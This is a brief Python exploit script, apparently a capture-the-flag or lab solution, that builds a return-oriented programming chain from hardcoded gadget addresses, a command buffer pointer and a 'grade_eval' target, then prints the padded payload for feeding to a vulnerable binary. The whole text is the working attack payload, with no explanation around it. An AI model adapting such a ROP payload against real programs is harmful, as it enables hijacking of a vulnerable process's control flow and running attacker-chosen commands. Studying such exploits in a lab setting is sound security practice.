import struct
import sys

def pack(x):
	return struct.pack("<Q",x)

pop_regs = 0x401a2a
call_reg = 0x401a10
align_ret = 0x401a34
command_buf = 0x602090
exit_ptr = 0x602060
grade_eval = 0x401978

chain = pack(align_ret)+pack(pop_regs)
chain += pack(0)+pack(1)+pack(command_buf)+pack(4)
chain += pack(0)+pack(0)+pack(call_reg)
chain += pack(0)+pack(0)+pack(1)+pack(exit_ptr)
chain += pack(0)+pack(0)+pack(0)+pack(call_reg)

payload = pack(grade_eval) + b"A"*8
payload += b"B"*8 + chain + b"\n"

sys.stdout.buffer.write(payload)
